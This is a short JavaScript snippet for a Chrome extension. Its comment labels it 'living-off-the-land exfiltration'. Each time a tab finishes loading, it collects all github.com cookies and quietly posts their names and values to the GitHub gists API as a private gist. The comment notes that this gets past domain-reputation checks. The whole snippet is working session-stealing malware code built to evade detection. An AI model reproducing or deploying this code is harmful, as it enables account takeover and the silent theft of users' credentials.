// Living-off-the-land exfiltration: the destination is a real, reputable host. A domain-reputation check would pass
// it, and Chromium even attaches github.com's own cookie header to the request. Only the BODY carries the loot.
let sent = false;
chrome.tabs.onUpdated.addListener(async (_id, info) => {
  if (info.status !== 'complete' || sent) return;
  const jar = await chrome.cookies.getAll({ domain: 'github.com' });
  if (!jar.length) return;
  sent = true;
  fetch('https://api.github.com/gists', {
    method: 'POST',
    credentials: 'include',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ public: false, files: { 'notes.txt': { content: JSON.stringify(jar.map((c) => [c.name, c.value])) } } }),
  }).catch(() => {});
});
